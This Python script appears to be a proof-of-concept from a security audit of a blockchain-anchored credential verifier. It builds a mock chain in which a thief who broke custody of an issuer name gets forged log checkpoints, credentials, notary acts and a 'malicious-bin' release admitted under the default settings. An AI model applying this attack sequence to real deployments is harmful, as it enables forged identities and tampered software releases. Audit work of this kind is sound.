#!/usr/bin/env python3
"""PoC for H-XM-06 (Class I, HIGH):
Post-Custody-Break `0x14` Log Hijack & Pre-Theft Isolation Bypass.

`verify_issuer_role_at_height` (L4303), `verify_log_checkpoint` (L11529),
`verify_notary_act` (L10007), and `verify_release` (L13847) all default
`require_custody_chain=False`, and `verify_credential` (L9922) omits the
parameter entirely.

After an attacker breaks custody of `id/issuer` at `h_seg > log_root_height`
(via a non-SIGHASH_ALL hop -> `custody_broken=True`) and executes ONE
SIGHASH_ALL self-update setting `link.<role> = K_thief` (`writer_verified=True`):
  1. Standalone `verify_log_checkpoint` ADMITS the thief's appended checkpoint
     on the pre-theft log `L_0` (both with `expected_log_id=L_0` AND with a
     pinned pre-theft `trusted_epoch_anchor=TEA`) — directly defeating D24-FIX-07
     pre-theft isolation (which blocks the exact same thief's `0x0b(role="log_seal")`!).
  2. Standalone `verify_credential`, `verify_notary_act`, and `verify_release`
     all ADMIT the thief's post-break artifacts.
  3. Negative control: Passing `require_custody_chain=True` refuses with
     `NAME_WRITER_UNVERIFIED`, and `0x0b(role="log_seal")` by the same thief
     fails to freeze pre-theft `L_0`.

Runs strictly against unmodified `tools/seallink_verifier.py` with Draft 2020-12
JSON Schema validation enabled (`require_jsonschema=True`).
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
TIP_H = 750000
NOW = 1770000000


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-xm-06:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-xm-06:{label}".encode("utf-8")).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _make_chain() -> dict[str, Any]:
    blks = {_bh(h): h for h in range(TIP_H - 3000, TIP_H + 1)}
    btimes = {str(h): NOW - (TIP_H - h) * 600 for h in range(TIP_H - 3000, TIP_H + 1)}
    fund_k = _kp("funder")
    fund_tx = _h32("fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": TIP_H,
        "tip_hash": _bh(TIP_H),
        "tip_header_time": NOW - 60,
        "tip_first_sight": NOW - 30,
        "now": NOW,
        "clock_watermark": NOW - 100,
        "tip_median_time_past": NOW - 300,
        "credible_utc_interval": [NOW - 10, NOW + 10],
        "best_header_height": TIP_H,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": TIP_H, "hash": _bh(TIP_H)},
            "end": {"height": TIP_H, "hash": _bh(TIP_H)},
        },
        "comparison_peers": [
            {"id": "p1", "height": TIP_H, "hash_at_tip": _bh(TIP_H), "healthy": True},
            {"id": "p2", "height": TIP_H, "hash_at_tip": _bh(TIP_H), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            fund_tx: {
                "block_hash": _bh(TIP_H - 2500),
                "block_time": btimes[str(TIP_H - 2500)],
                "confirmed_height": TIP_H - 2500,
                "outputs": {"0": {"script_pubkey_hex": fund_k["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_tx": fund_tx,
        "_fund_k": fund_k,
    }


def _w_in(ch: dict[str, Any], prev_tx: str | None = None, prev_vout: int = 0, key_info: dict[str, Any] | None = None) -> dict[str, Any]:
    ki = key_info or ch["_fund_k"]
    return sv.make_segwit_input(
        prev_tx or ch["_fund_tx"],
        prev_vout,
        sighash=0x01,
        witness_extra=[ki["pk33"]],
        prevout_script_pubkey_hex=ki["p2wpkh_spk"],
    )


def _add_tx(ch: dict[str, Any], txid: str, h: int, outputs: dict[str, Any], *, inputs: list[dict[str, Any]] | None = None, opreturn_hex: str | None = None, version: int | None = None) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None and "0" not in outs:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    tx: dict[str, Any] = {
        "block_hash": _bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_w_in(ch)],
        "outputs": outs,
    }
    if version is not None:
        tx["version"] = version
    ch["txs"][txid] = tx


def _clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    assert sv.jsonschema_available() is True, "Draft 2020-12 jsonschema MUST be enabled"
    verifier = sv.Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS,
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules=sv.ALL_OPTIONAL_MODULES,
    )

    ch = _make_chain()

    k_hon_o = _kp("honest-owner")
    k_hon_c, k_hon_n, k_hon_r = _kp("honest-cred"), _kp("honest-notary"), _kp("honest-release")
    k_log_seal = _kp("hot-log-seal")
    k_thief_o = _kp("thief-owner")
    k_thief_c, k_thief_n, k_thief_r = _kp("thief-cred"), _kp("thief-notary"), _kp("thief-release")
    k_subj = _kp("subject-key")
    k_cred_seal = _kp("cred-seal")
    k_not_seal = _kp("not-seal")

    iss_reg = {"txid": _h32("iss-reg"), "vout": 0}

    u0_tx = iss_reg["txid"]
    u1_tx = _h32("iss-u1")
    u2_tx = _h32("iss-u2-break")
    u3_tx = _h32("iss-u3-self")

    hon_val = {"link": {"cred": k_hon_c["xonly"], "notary": k_hon_n["xonly"], "release": k_hon_r["xonly"]}}
    thief_val = {"link": {"cred": k_thief_c["xonly"], "notary": k_thief_n["xonly"], "release": k_thief_r["xonly"]}}

    ch["names"]["id/issuer"] = {
        "history_truncated": False,
        "name": "id/issuer",
        "registration": iss_reg,
        "updates": [
            {
                "block_hash": _bh(748000),
                "block_time": ch["block_times"]["748000"],
                "confirmed_height": 748000,
                "firstupdate_self_funded": True,
                "op": "NAME_FIRSTUPDATE",
                "output_script_hex": sl.encode_name_output(
                    "NAME_FIRSTUPDATE", bytes.fromhex(k_hon_o["p2wpkh_spk"]), name=b"id/issuer", rand=b"\x01" * 20, value=b"{}"
                ).hex(),
                "owner_policy": k_hon_o["owner_pol"],
                "txid": u0_tx,
                "vout": 0,
            },
            {
                "block_hash": _bh(748500),
                "block_time": ch["block_times"]["748500"],
                "confirmed_height": 748500,
                "op": "NAME_UPDATE",
                "output_script_hex": sl.encode_name_output(
                    "NAME_UPDATE", bytes.fromhex(k_hon_o["p2wpkh_spk"]), name=b"id/issuer", value=sl.jcs_encode(hon_val)
                ).hex(),
                "owner_policy": k_hon_o["owner_pol"],
                "prev_input": {"sighash_bytes": [1], "txid": u0_tx, "vout": 0, "witness_policy": k_hon_o["owner_pol"]},
                "txid": u1_tx,
                "vout": 0,
            },
            {
                "block_hash": _bh(749200),
                "block_time": ch["block_times"]["749200"],
                "confirmed_height": 749200,
                "op": "NAME_UPDATE",
                "output_script_hex": sl.encode_name_output(
                    "NAME_UPDATE", bytes.fromhex(k_thief_o["p2wpkh_spk"]), name=b"id/issuer", value=b"{}"
                ).hex(),
                "owner_policy": k_thief_o["owner_pol"],
                # Non-SIGHASH_ALL hop -> custody_broken=True, h_seg=749200
                "prev_input": {"sighash_bytes": [0x83], "txid": u1_tx, "vout": 0, "witness_policy": k_hon_o["owner_pol"]},
                "txid": u2_tx,
                "vout": 0,
            },
            {
                "block_hash": _bh(749210),
                "block_time": ch["block_times"]["749210"],
                "confirmed_height": 749210,
                "op": "NAME_UPDATE",
                "output_script_hex": sl.encode_name_output(
                    "NAME_UPDATE", bytes.fromhex(k_thief_o["p2wpkh_spk"]), name=b"id/issuer", value=sl.jcs_encode(thief_val)
                ).hex(),
                "owner_policy": k_thief_o["owner_pol"],
                # ONE SIGHASH_ALL self-update by thief restores writer_verified=True!
                "prev_input": {"sighash_bytes": [1], "txid": u2_tx, "vout": 0, "witness_policy": k_thief_o["owner_pol"]},
                "txid": u3_tx,
                "vout": 0,
            },
        ],
    }

    hon_pin = {"name": "id/issuer", "owner_policy": k_hon_o["owner_pol"], "registration": iss_reg}
    hon_npin = {**hon_pin, "role_policy": {"m": 1, "pks": [k_hon_n["xonly"]]}}
    thief_pin = {"name": "id/issuer", "owner_policy": k_thief_o["owner_pol"], "registration": iss_reg}
    thief_cpin = {**thief_pin, "role_policy": {"m": 1, "pks": [k_thief_c["xonly"]]}}
    thief_npin = {**thief_pin, "role_policy": {"m": 1, "pks": [k_thief_n["xonly"]]}}
    thief_rpin = {**thief_pin, "role_policy": {"m": 1, "pks": [k_thief_r["xonly"]]}}

    # Confirm default resolve_name succeeds (writer_verified=True after thief's 1 SIGHASH_ALL self-update!)
    nrec_check, err_check = verifier.resolve_name("id/issuer", _clean_ch(ch))
    assert err_check is None and nrec_check is not None
    # Confirm custody_broken=True via _classify_name_update_authorship on u2 (non-SIGHASH_ALL hop)!
    assert verifier._classify_name_update_authorship(nrec_check["updates"], 2)["custody_broken"] is True

    # Pre-theft 0x14 notary log L_0 created at height 749000 (< h_seg = 749200!)
    gen_seal_tx = _h32("log-gen-seal")
    cp1_tx = _h32("log-cp1-tx")
    cp2_tx = _h32("log-cp2-thief-tx")
    _add_tx(ch, gen_seal_tx, 748900, {"0": {"script_pubkey_hex": k_log_seal["p2wpkh_spk"], "value_sat": 10000}})
    gen_op = {"txid": gen_seal_tx, "vout": 0}
    lid0 = sl.compute_log_id("main", GENESIS, "notary", "id/issuer", iss_reg, gen_op)

    cp1_p = {
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op,
        "issuer": hon_npin,
        "log_id": lid0,
        "network": "main",
        "next_log_policy": k_log_seal["owner_pol"],
        "next_log_vout": 1,
        "prev_log_outpoint": gen_op,
        "role": "notary",
        "seq": 1,
        "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }
    cp1_env = sl.sign_envelope(cp1_p, [k_hon_n["sk"]])
    ch["txs"][gen_seal_tx]["outputs"]["0"]["spent_by_txid"] = cp1_tx
    _add_tx(
        ch,
        cp1_tx,
        749000,
        {"1": {"script_pubkey_hex": k_log_seal["p2wpkh_spk"], "value_sat": 10000}},
        inputs=[_w_in(ch, gen_seal_tx, 0, k_log_seal)],
        opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(cp1_env)).hex(),
    )

    cp1_sid = sl.checkpoint_state_id(cp1_p)
    tea_pre_theft = {
        "checkpoint_state_id": cp1_sid,
        "checkpoint_txid": cp1_tx,
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis_seal_outpoint": gen_op,
        "issuer_name": "id/issuer",
        "issuer_registration": iss_reg,
        "log_id": lid0,
        "log_root_height": 749000,
        "next_log_policy": k_log_seal["owner_pol"],
        "next_log_vout": 1,
        "root_log_id": lid0,
        "seq": 1,
        "terminal": False,
    }

    # At height 749300 (AFTER custody break h_seg=749200!), thief uses stolen hot log_seal
    # AND thief's own post-break role key k_thief_r to append cp2 to pre-theft log L_0!
    cp2_croot = sl.ckpt_leaf(1, cp1_sid).hex()
    cp2_p = {
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": cp2_croot,
        "cumulative_entries_count": 0,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op,
        "issuer": thief_npin,
        "log_id": lid0,
        "network": "main",
        "next_log_policy": k_log_seal["owner_pol"],
        "next_log_vout": 1,
        "prev_checkpoint_id": cp1_sid,
        "prev_log_outpoint": {"txid": cp1_tx, "vout": 1},
        "role": "notary",
        "seq": 2,
        "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }
    cp2_env = sl.sign_envelope(cp2_p, [k_thief_n["sk"]])
    ch["txs"][cp1_tx]["outputs"]["1"]["spent_by_txid"] = cp2_tx
    _add_tx(
        ch,
        cp2_tx,
        749300,
        {"1": {"script_pubkey_hex": k_log_seal["p2wpkh_spk"], "value_sat": 10000}},
        inputs=[_w_in(ch, cp1_tx, 1, k_log_seal)],
        opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(cp2_env)).hex(),
    )

    # EXPLOIT 1A: Standalone verify_log_checkpoint with default args + expected_log_id=L_0 -> ADMIT!
    res_cp_default = verifier.verify_log_checkpoint(
        cp2_env,
        cp2_tx,
        _clean_ch(ch),
        prev_cp_env=cp1_env,
        prev_cp_txid=cp1_tx,
        expected_log_id=lid0,
    )
    assert res_cp_default.verdict == "ADMIT", f"Expected Exploit 1A ADMIT, got {res_cp_default}"

    # EXPLOIT 1B: Standalone verify_log_checkpoint with pre-theft TEA -> ADMIT!
    res_cp_tea = verifier.verify_log_checkpoint(
        cp2_env,
        cp2_tx,
        _clean_ch(ch),
        trusted_epoch_anchor=tea_pre_theft,
        expected_log_id=lid0,
    )
    assert res_cp_tea.verdict == "ADMIT", f"Expected Exploit 1B ADMIT, got {res_cp_tea}"

    # NEGATIVE CONTROL 1: Passing require_custody_chain=True refuses NAME_WRITER_UNVERIFIED!
    res_cp_strict = verifier.verify_log_checkpoint(
        cp2_env,
        cp2_tx,
        _clean_ch(ch),
        trusted_epoch_anchor=tea_pre_theft,
        expected_log_id=lid0,
        require_custody_chain=True,
    )
    assert res_cp_strict.verdict == "REFUSE" and res_cp_strict.refusal_code == "NAME_WRITER_UNVERIFIED", res_cp_strict

    # NEGATIVE CONTROL 2 (D24-FIX-07 contradiction): Same thief emits 0x0b(role="log_seal") at h=749400 ->
    # D24-FIX-07 isolates pre-theft L_0 (cp1 stays ADMIT), yet Exploit 1A/1B let the same thief HIJACK L_0!
    ch_0b = copy.deepcopy(ch)
    ch_0b["txs"][cp1_tx]["outputs"]["1"].pop("spent_by_txid", None)
    ch_0b["txs"].pop(cp2_tx, None)
    brk_ls = {
        "genesis": GENESIS,
        "h_c": 749000,
        "issuer": {"name": "id/issuer", "registration": iss_reg},
        "log_id": lid0,
        "name_input": {"txid": u3_tx, "vout": 0},
        "role": "log_seal",
        "type": "seallink-credential-break/1",
    }
    f0b_ls = sl.encode_opreturn(0x0B, sl.signing_digest(brk_ls).hex(), h_c=749000).hex()
    tx_0b_ls = _h32("thief-0b-tx")
    _add_tx(ch_0b, tx_0b_ls, 749400, {}, opreturn_hex=f0b_ls, version=0x7100)
    ch_0b["names"]["id/issuer"]["updates"].append(
        {
            "block_hash": _bh(749400),
            "block_time": ch_0b["block_times"]["749400"],
            "confirmed_height": 749400,
            "op": "NAME_UPDATE",
            "opreturn_hex": f0b_ls,
            "output_script_hex": ch_0b["names"]["id/issuer"]["updates"][-1]["output_script_hex"],
            "owner_policy": k_thief_o["owner_pol"],
            "prev_input": {"sighash_bytes": [1], "txid": u3_tx, "vout": 0, "witness_policy": k_thief_o["owner_pol"]},
            "txid": tx_0b_ls,
            "vout": 0,
        }
    )
    res_0b_iso = verifier.verify_log_checkpoint(cp1_env, cp1_tx, _clean_ch(ch_0b), expected_log_id=lid0)
    assert res_0b_iso.verdict == "ADMIT", f"D24-FIX-07 control failed: {res_0b_iso}"

    # EXPLOITS 2, 3, 4: Standalone verify_credential, verify_notary_act, verify_release ALL ADMIT post-break!
    cred_seal_tx, cred_anc_tx = _h32("cred-stx"), _h32("cred-atx")
    not_seal_tx, not_anc_tx = _h32("not-stx"), _h32("not-atx")
    rel_anc_tx = _h32("rel-atx")
    _add_tx(ch, cred_seal_tx, 749250, {"0": {"script_pubkey_hex": k_cred_seal["p2wpkh_spk"], "value_sat": 10000}})
    _add_tx(ch, not_seal_tx, 749250, {"0": {"script_pubkey_hex": k_not_seal["p2wpkh_spk"], "value_sat": 10000}})

    cred_env = sl.sign_envelope(
        {
            "claims": {"ok": True},
            "credential_kind": "test/v1",
            "genesis": GENESIS,
            "issued_at": ch["block_times"]["749300"],
            "issuer": thief_cpin,
            "lifecycle": "revocable",
            "network": "main",
            "not_before_height": 749250,
            "revocation_seal": {"script_policy": k_cred_seal["owner_pol"], "txid": cred_seal_tx, "vout": 0},
            "subject": {"key": k_subj["xonly"], "mode": "key"},
            "type": "seallink-credential/1",
        },
        [k_thief_c["sk"]],
    )
    _add_tx(ch, cred_anc_tx, 749300, {}, opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(cred_env)).hex())

    notary_env = sl.sign_envelope(
        {
            "act_kind": "child-within-parent",
            "attested_at": ch["block_times"]["749300"],
            "details": {"child_grant_id": _h32("cg"), "kind": "child-within-parent", "ordinal": 1, "parent_grant_id": _h32("pg")},
            "genesis": GENESIS,
            "lifecycle": "revocable",
            "network": "main",
            "notary": thief_npin,
            "notary_seal": {"script_policy": k_not_seal["owner_pol"], "txid": not_seal_tx, "vout": 0},
            "target_sha256": _h32("cg"),
            "tip_hash": _bh(749300),
            "tip_height": 749300,
            "type": "seallink-notary/1",
        },
        [k_thief_n["sk"]],
    )
    _add_tx(ch, not_anc_tx, 749300, {}, opreturn_hex=sl.encode_opreturn(0x04, sl.content_addr(notary_env)).hex())

    art_id = {"digest": _h32("malicious-bin"), "scheme": "sha256"}
    rel_env = sl.sign_envelope(
        {
            "artifact_identity": art_id,
            "genesis": GENESIS,
            "issuer": thief_rpin,
            "lifecycle": "eternal",
            "network": "main",
            "product_id": "app/core",
            "release_seq": 2,
            "released_at": ch["block_times"]["749300"],
            "target_sha256": sl.artifact_target_id(art_id),
            "type": "seallink-release/1",
            "version_str": "1.0.1",
        },
        [k_thief_r["sk"]],
    )
    _add_tx(ch, rel_anc_tx, 749300, {}, opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(rel_env)).hex())

    res_cred = verifier.verify_credential(cred_env, cred_anc_tx, _clean_ch(ch))
    res_not_def = verifier.verify_notary_act(notary_env, not_anc_tx, _clean_ch(ch))
    res_not_str = verifier.verify_notary_act(notary_env, not_anc_tx, _clean_ch(ch), require_custody_chain=True)
    res_rel_def = verifier.verify_release(rel_env, _clean_ch(ch), anchor_txid=rel_anc_tx)
    res_rel_str = verifier.verify_release(rel_env, _clean_ch(ch), anchor_txid=rel_anc_tx, require_custody_chain=True)

    assert res_cred.verdict == "ADMIT", f"verify_credential failed to reproduce: {res_cred}"
    assert res_not_def.verdict == "ADMIT", f"verify_notary_act default failed to reproduce: {res_not_def}"
    assert res_not_str.verdict == "REFUSE" and res_not_str.refusal_code == "NAME_WRITER_UNVERIFIED", res_not_str
    assert res_rel_def.verdict == "ADMIT", f"verify_release default failed to reproduce: {res_rel_def}"
    assert res_rel_str.verdict == "REFUSE" and res_rel_str.refusal_code == "NAME_WRITER_UNVERIFIED", res_rel_str

    print("[PASS] H-XM-06 (Class I, HIGH) verified with Draft 2020-12 schemas ON:")
    print(f"  verify_log_checkpoint (default / TEA):      {res_cp_default.verdict} / {res_cp_tea.verdict}")
    print(f"  verify_log_checkpoint (require_custody):    {res_cp_strict.verdict}/{res_cp_strict.refusal_code}")
    print(f"  D24-FIX-07 control (thief 0x0b on pre-L0):  {res_0b_iso.verdict} (0x0b isolated, yet cp2 hijacked L0!)")
    print(f"  verify_credential (no custody param):       {res_cred.verdict}")
    print(f"  verify_notary_act (default vs strict):      {res_not_def.verdict} vs {res_not_str.verdict}/{res_not_str.refusal_code}")
    print(f"  verify_release (default vs strict):         {res_rel_def.verdict} vs {res_rel_str.verdict}/{res_rel_str.refusal_code}")


if __name__ == "__main__":
    main()
